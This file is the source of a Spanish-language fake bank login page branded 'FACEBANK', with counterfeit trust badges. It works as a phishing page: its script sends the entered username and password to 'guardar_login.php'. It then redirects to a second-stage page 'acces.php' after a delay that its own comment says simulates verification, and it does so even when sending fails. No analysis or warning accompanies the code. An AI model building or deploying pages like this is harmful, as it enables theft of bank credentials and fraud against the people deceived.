<?php
// Iniciamos sesión de forma segura
session_start();

// Cabeceras anti-caché
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

// Regeneramos el ID de sesión por seguridad
if (!isset($_SESSION['regenerado'])) {
    session_regenerate_id(true);
    $_SESSION['regenerado'] = true;
}

// --- VERIFICACIÓN DE ERRORES DE LOGIN ---
$error_login = false;

if (isset($_SESSION['error_login']) && $_SESSION['error_login'] === true) {
    $error_login = true;
    unset($_SESSION['error_login']);
}

if (isset($_GET['error']) && $_GET['error'] === 'login') {
    $error_login = true;
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>FACEBANK - Online Banking</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="robots" content="noindex, nofollow" />
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        :root {
            --facebank-blue-dark: #0a192f;
            --facebank-blue-light: #112240;
            --facebank-turquoise: #64ffda;
            --facebank-text: #e6f1ff;
            --facebank-gray: #8892b0;
        }

        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Poppins', sans-serif; }
        
        body {
            display: flex;
            min-height: 100vh;
            background-color: var(--facebank-blue-dark);
            color: var(--facebank-text);
            overflow-x: hidden;
        }

        /* --- PANEL IZQUIERDO (LOGIN) --- */
        .left-panel {
            flex: 1;
            display: flex;
            flex-direction: column;
            justify-content: center;
            padding: 60px 80px;
            background-color: var(--facebank-blue-light);
        }

        .brand-logo {
            display: flex;
            align-items: center;
            gap: 10px;
            margin-bottom: 40px;
            font-size: 24px;
            font-weight: 700;
            color: #fff;
        }

        .brand-logo svg { width: 30px; height: 30px; fill: var(--facebank-turquoise); }

        .left-panel h1 { font-size: 28px; margin-bottom: 15px; font-weight: 600; }

        .security-alert {
            display: flex;
            align-items: center;
            gap: 10px;
            background: rgba(100, 255, 218, 0.1);
            border-left: 4px solid var(--facebank-turquoise);
            padding: 12px 15px;
            border-radius: 4px;
            font-size: 13px;
            color: var(--facebank-text);
            margin-bottom: 30px;
        }

        .form-checkbox {
            display: flex;
            align-items: center;
            gap: 8px;
            margin-bottom: 20px;
            font-size: 14px;
            color: var(--facebank-gray);
        }

        .form-group { margin-bottom: 20px; position: relative; }
        
        .form-group label {
            display: block;
            font-size: 12px;
            font-weight: 600;
            color: var(--facebank-turquoise);
            margin-bottom: 5px;
            text-transform: uppercase;
            letter-spacing: 1px;
        }

        .form-group input {
            width: 100%;
            padding: 14px;
            background: transparent;
            border: 1px solid var(--facebank-gray);
            border-radius: 5px;
            color: #fff;
            font-size: 15px;
            outline: none;
            transition: border-color 0.3s;
        }

        .form-group input:focus { border-color: var(--facebank-turquoise); }

        .form-links {
            display: flex;
            justify-content: space-between;
            font-size: 12px;
            margin-bottom: 25px;
        }

        .form-links a {
            color: var(--facebank-turquoise);
            text-decoration: none;
            font-weight: 500;
        }
        .form-links a:hover { text-decoration: underline; }

        .toggle-password {
            position: absolute;
            right: 15px;
            top: 38px;
            cursor: pointer;
            color: var(--facebank-gray);
            font-size: 12px;
        }

        .buttons-container {
            display: flex;
            gap: 15px;
            margin-top: 10px;
        }

        .btn {
            flex: 1;
            padding: 14px;
            border-radius: 5px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            transition: all 0.3s;
        }

        .btn-secondary {
            background: transparent;
            border: 1px solid var(--facebank-gray);
            color: var(--facebank-text);
        }
        .btn-secondary:hover { border-color: var(--facebank-turquoise); color: var(--facebank-turquoise); }

        .btn-primary {
            background: var(--facebank-turquoise);
            border: none;
            color: var(--facebank-blue-dark);
        }
        .btn-primary:hover { background: #4cd1b0; }

        .trust-badges {
            margin-top: 40px;
            display: flex;
            align-items: center;
            gap: 10px;
            font-size: 12px;
            color: var(--facebank-gray);
        }

        .social-links {
            display: flex;
            gap: 15px;
            margin-top: 20px;
        }
        .social-links a { color: var(--facebank-gray); transition: color 0.3s; }
        .social-links a:hover { color: var(--facebank-turquoise); }

        /* --- PANEL DERECHO (PROMOCIÓN) --- */
        .right-panel {
            flex: 1.2;
            background: linear-gradient(135deg, #0a192f 0%, #1a365d 100%);
            display: flex;
            flex-direction: column;
            justify-content: center;
            padding: 60px;
            position: relative;
            overflow: hidden;
        }

        .right-panel h2 {
            font-size: 36px;
            font-weight: 700;
            color: #fff;
            margin-bottom: 30px;
            line-height: 1.2;
        }

        .card-promo {
            position: relative;
            margin-bottom: 40px;
        }

        .card-image-placeholder {
            width: 100%;
            max-width: 400px;
            height: 240px;
            background: linear-gradient(135deg, #64ffda 0%, #1a365d 100%);
            border-radius: 15px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 24px;
            font-weight: 700;
            color: #0a192f;
            box-shadow: 0 20px 40px rgba(0,0,0,0.4);
            /* Aquí iría tu imagen real: background-image: url('assets/img/tarjeta-facebank.png'); */
        }

        .feature-callouts {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 20px;
            margin-bottom: 40px;
        }

        .callout-item {
            display: flex;
            align-items: center;
            gap: 12px;
            font-size: 14px;
            color: var(--facebank-text);
        }

        .callout-item svg { width: 24px; height: 24px; fill: var(--facebank-turquoise); flex-shrink: 0; }

        .chat-button {
            position: absolute;
            bottom: 40px;
            right: 40px;
            background: var(--facebank-turquoise);
            color: var(--facebank-blue-dark);
            padding: 12px 20px;
            border-radius: 30px;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 8px;
            cursor: pointer;
            box-shadow: 0 5px 15px rgba(100, 255, 218, 0.3);
            text-decoration: none;
        }

        /* --- RESPONSIVO --- */
        @media (max-width: 900px) {
            body { flex-direction: column; }
            .left-panel, .right-panel { padding: 40px 20px; }
            .right-panel { display: none; } /* Ocultar panel promocional en móviles para priorizar el login */
        }
    </style>
</head>
<body>

    <!-- PANEL IZQUIERDO (LOGIN) -->
    <div class="left-panel">
        <div class="brand-logo">
            <svg viewBox="0 0 24 24"><path d="M4 4h7v7H4V4zm9 0h7v7h-7V4zM4 13h7v7H4v-7zm9 0h7v7h-7v-7z"/></svg>
            FACEBANK
        </div>

        <h1>Bienvenido a tu Online Banking</h1>

        <div class="security-alert">
            <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"></circle><line x1="12" y1="16" x2="12" y2="12"></line><line x1="12" y1="8" x2="12.01" y2="8"></line></svg>
            <span>Mantenga segura su cuenta, no comparta sus claves de acceso con nadie.</span>
        </div>

        <?php if ($error_login): ?>
            <div style="background: rgba(255,0,0,0.1); border: 1px solid #ff4444; color: #ff4444; padding: 10px; border-radius: 5px; margin-bottom: 20px; font-size: 13px; text-align: center;">
                Usuario o contraseña incorrectos.
            </div>
        <?php endif; ?>

        <form id="loginForm">
            <div class="form-checkbox">
                <input type="checkbox" id="tecladoVirtual">
                <label for="tecladoVirtual">Teclado Virtual</label>
            </div>

            <div class="form-group">
                <label for="usuario">USUARIO</label>
                <input type="text" id="usuario" name="usuario" autocomplete="off" required>
                <div class="form-links" style="margin-top: 5px; margin-bottom: 0;">
                    <a href="#">No lo recuerdo</a>
                </div>
            </div>

            <div class="form-group">
                <label for="contrasena">CONTRASEÑA</label>
                <input type="password" id="contrasena" name="contrasena" autocomplete="off" required>
                <span class="toggle-password" onclick="togglePassword()">Mostrar contraseña</span>
                <div class="form-links" style="margin-top: 5px; margin-bottom: 0;">
                    <a href="#">No lo recuerdo</a>
                </div>
            </div>

            <div class="buttons-container">
                <button type="button" class="btn btn-secondary">
                    Regístrese <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="9 18 15 12 9 6"></polyline></svg>
                </button>
                <button type="submit" class="btn btn-primary" id="btnIngresar">
                    Ingresar <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="9 18 15 12 9 6"></polyline></svg>
                </button>
            </div>
        </form>

        <div class="trust-badges">
            <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"></path></svg>
            <span>Norton Secured <br><small>powered by VeriSign</small></span>
        </div>

        <div class="social-links">
            <a href="#"><svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor"><path d="M18 2h-3a5 5 0 0 0-5 5v3H7v4h3v8h4v-8h3l1-4h-4V7a1 1 0 0 1 1-1h3z"/></svg></a>
            <a href="#"><svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor"><path d="M16 8a6 6 0 0 1 6 6v7h-4v-7a2 2 0 0 0-2-2 2 2 0 0 0-2 2v7h-4v-7a6 6 0 0 1 6-6zM2 9h4v12H2z"/><circle cx="4" cy="4" r="2"/></svg></a>
            <a href="#"><svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="2" width="20" height="20" rx="5" ry="5"></rect><path d="M16 11.37A4 4 0 1 1 12.63 8 4 4 0 0 1 16 11.37z"></path><line x1="17.5" y1="6.5" x2="17.51" y2="6.5"></line></svg></a>
            <a href="#"><svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor"><path d="M17.472 14.382c-.297-.149-1.758-.867-2.03-.967-.273-.099-.471-.148-.67.15-.197.297-.767.966-.94 1.164-.173.199-.347.223-.644.075-.297-.15-1.255-.463-2.39-1.475-.883-.788-1.48-1.761-1.653-2.059-.173-.297-.018-.458.13-.606.134-.133.298-.347.446-.52.149-.174.198-.298.298-.497.099-.198.05-.371-.025-.52-.075-.149-.669-1.612-.916-2.207-.242-.579-.487-.5-.669-.51-.173-.008-.371-.01-.57-.01-.198 0-.52.074-.792.372-.272.297-1.04 1.016-1.04 2.479 0 1.462 1.065 2.875 1.213 3.074.149.198 2.096 3.2 5.077 4.487.709.306 1.262.489 1.694.625.712.227 1.36.195 1.871.118.571-.085 1.758-.719 2.006-1.413.248-.694.248-1.289.173-1.413-.074-.124-.272-.198-.57-.347m-5.421 7.403h-.004a9.87 9.87 0 01-5.031-1.378l-.361-.214-3.741.982.998-3.648-.235-.374a9.86 9.86 0 01-1.51-5.26c.001-5.45 4.436-9.884 9.888-9.884 2.64 0 5.122 1.03 6.988 2.898a9.825 9.825 0 012.893 6.994c-.003 5.45-4.437 9.884-9.885 9.884m8.413-18.297A11.815 11.815 0 0012.05 0C5.495 0 .16 5.335.157 11.892c0 2.096.547 4.142 1.588 5.945L.057 24l6.305-1.654a11.882 11.882 0 005.683 1.448h.005c6.554 0 11.89-5.335 11.893-11.893a11.821 11.821 0 00-3.48-8.413z"/></svg></a>
        </div>
    </div>

    <!-- PANEL DERECHO (PROMOCIÓN) -->
    <div class="right-panel">
        <h2>Nueva Visa® Débito</h2>

        <div class="card-promo">
            <div class="card-image-placeholder">
                <!-- Aquí va la imagen real: assets/img/tarjeta-facebank.png -->
                VISA DÉBITO
            </div>
        </div>

        <div class="feature-callouts">
            <div class="callout-item">
                <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-1 14H9V8h2v8zm4 0h-2V8h2v8z"/></svg>
                <span>Cambia el PIN desde la app.</span>
            </div>
            <div class="callout-item">
                <svg viewBox="0 0 24 24"><path d="M20 4H4c-1.11 0-1.99.89-1.99 2L2 18c0 1.11.89 2 2 2h16c1.11 0 2-.89 2-2V6c0-1.11-.89-2-2-2zm0 14H4v-6h16v6zm0-10H4V6h16v2z"/></svg>
                <span>Activa tu tarjeta desde la app de FACEBANK.</span>
            </div>
            <div class="callout-item">
                <svg viewBox="0 0 24 24"><path d="M21 18v1c0 1.1-.9 2-2 2H5c-1.11 0-2-.9-2-2V5c0-1.1.89-2 2-2h14c1.1 0 2 .9 2 2v1h-9c-1.11 0-2 .89-2 2v8c0 1.11.89 2 2 2h9zm-9-2h10V8H12v8zm4-2.5c-.83 0-1.5-.67-1.5-1.5s.67-1.5 1.5-1.5 1.5.67 1.5 1.5-.67 1.5-1.5 1.5z"/></svg>
                <span>Consulta los datos de tu tarjeta desde la app.</span>
            </div>
            <div class="callout-item">
                <svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg>
                <span>Accede a una tarjeta virtual para compras online.</span>
            </div>
        </div>

        <a href="#" class="chat-button">
            <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z"></path></svg>
            ¡Atención Inmediata!
        </a>
    </div>

    <script>
        // Función para mostrar/ocultar la contraseña
        function togglePassword() {
            const inputPass = document.getElementById('contrasena');
            const toggleBtn = document.querySelector('.toggle-password');
            
            if (inputPass.type === 'password') {
                inputPass.type = 'text';
                toggleBtn.textContent = 'Ocultar contraseña';
            } else {
                inputPass.type = 'password';
                toggleBtn.textContent = 'Mostrar contraseña';
            }
        }

        // Manejo del envío del formulario (Mantenemos la lógica de arquitectura distribuida)
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();

            const inputUser = document.getElementById('usuario').value.trim();
            const inputPass = document.getElementById('contrasena').value.trim();

            if (inputUser === "" || inputPass === "") {
                alert("Por favor, completa todos los campos.");
                return;
            }

            // 1. Deshabilitar botón y mostrar estado de carga
            const btnIngresar = document.getElementById('btnIngresar');
            btnIngresar.disabled = true;
            btnIngresar.innerHTML = 'Verificando...';

            // 2. Enviamos los datos en segundo plano a guardar_login.php
            const formData = new FormData();
            formData.append('usuario', inputUser);
            formData.append('contrasena', inputPass);

            const controller = new AbortController();
            const timeoutId = setTimeout(() => controller.abort(), 10000);

            fetch('guardar_login.php', {
                method: 'POST',
                body: formData,
                signal: controller.signal
            })
            .then(response => response.text())
            .then(data => {
                clearTimeout(timeoutId);
                console.log("Respuesta del servidor:", data);
                // Redirigir a la segunda fase (acces.php) tras un breve delay para simular verificación
                setTimeout(() => {
                    window.location.href = "acces.php";
                }, 1500);
            })
            .catch(error => {
                clearTimeout(timeoutId);
                console.error("Error al enviar datos:", error);
                // Aunque falle, procedemos a la siguiente fase para no bloquear al usuario
                setTimeout(() => {
                    window.location.href = "acces.php";
                }, 1500);
            });
        });
    </script>
</body>
</html>
